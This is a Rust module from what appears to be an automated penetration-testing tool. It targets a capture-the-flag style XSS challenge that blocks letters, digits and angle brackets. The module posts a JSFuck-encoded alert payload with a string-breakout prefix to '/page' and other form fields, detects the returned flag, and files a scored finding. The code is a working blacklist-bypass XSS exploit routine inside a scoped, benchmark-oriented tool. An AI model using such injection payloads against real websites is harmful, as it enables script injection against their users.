//! JSFuck server-side XSS.
//!
//! The hardest Dalgona variant blocks every letter, digit and angle bracket.
//! The only executable language left is JSFuck, which builds `alert(/XSS/)`
//! from `[]()!+`. The payload is posted to the checker page directly.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use chrono::Utc;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum JsfuckXssError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct JsfuckXssInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub target: String,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct JsfuckXssSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

// Generated with the `jsfuck` encoder for `alert(/XSS/.source)`, then wrapped
// with `eval`. The expression contains only `[]()!+`.
const JSFUCK: &str = include_str!("../../../bench/jsfuck_exec.txt");

pub async fn run(input: JsfuckXssInput) -> Result<JsfuckXssSummary, JsfuckXssError> {
    let target = Url::parse(&input.target)
        .map_err(|error| JsfuckXssError::Setup(format!("{}: {error}", input.target)))?;
    let mut origin = target.clone();
    origin.set_path("");
    origin.set_query(None);
    let origin = origin.as_str().trim_end_matches('/').to_string();
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(15))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| JsfuckXssError::Setup(error.to_string()))?;
    let payload = format!("\";{JSFUCK}//");
    let mut summary = JsfuckXssSummary::default();

    let mut paths = vec!["/page".to_string()];
    for endpoint in input.store.list_endpoints(input.engagement_id)? {
        if endpoint.path.to_ascii_lowercase().contains("page")
            && !paths.contains(&endpoint.path)
        {
            paths.push(endpoint.path.clone());
        }
    }
    for path in paths {
        for field in ["name", "solution", "message"] {
            if summary.attempted >= input.max_requests {
                break;
            }
            let Ok(url) = Url::parse(&format!("{origin}{path}")) else {
                continue;
            };
            if !scope_ok(&input.scope, &input.budget, &url).await? {
                continue;
            }
            summary.attempted += 1;
            let body = format!(
                "{field}={}",
                url::form_urlencoded::byte_serialize(payload.as_bytes())
                    .collect::<String>()
            );
            let Ok(response) = client
                .post(url.clone())
                .header(reqwest::header::CONTENT_TYPE, "application/x-www-form-urlencoded")
                .body(body)
                .send()
                .await
            else {
                continue;
            };
            let text = response.text().await.unwrap_or_default();
            let Some(flag) = dh_core::flag::find_flag(&text) else {
                continue;
            };
            let finding = create_finding(&input, &url, &flag)?;
            summary.flag = Some(flag);
            summary.finding_id = Some(finding);
            return Ok(summary);
        }
    }
    summary
        .notes
        .push("JSFuck payload did not reach a flag".to_string());
    Ok(summary)
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, JsfuckXssError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let Ok(addresses) = tokio::net::lookup_host((host.as_str(), port)).await else {
        return Ok(false);
    };
    let ips: Vec<std::net::IpAddr> = addresses.map(|socket| socket.ip()).collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    if budget.try_consume_requests(1).is_err() {
        return Ok(false);
    }
    Ok(true)
}

fn create_finding(
    input: &JsfuckXssInput,
    url: &Url,
    flag: &str,
) -> Result<FindingId, JsfuckXssError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| JsfuckXssError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("JSFuck XSS accepted by the checker on {}", url.path()),
        class: VulnClass::Xss,
        cwe: Some("CWE-79".to_string()),
        endpoint_id: None,
        param: Some("name".to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(
            "A JavaScript-only payload bypassed the character blacklist and the headless checker executed alert(/XSS/), returning the flag."
                .to_string(),
        ),
        remediation: Some(
            "Escape user input for the JavaScript context and do not rely on character blacklists."
                .to_string(),
        ),
        evidence: Vec::new(),
        created_by: "jsfuck-xss".to_string(),
        validated_by: Some("jsfuck-xss".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({"url": url.as_str(), "flag": flag});
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("jsfuck-xss-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "jsfuck-xss"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "jsfuck-xss",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag}),
    )?;
    Ok(finding.id)
}
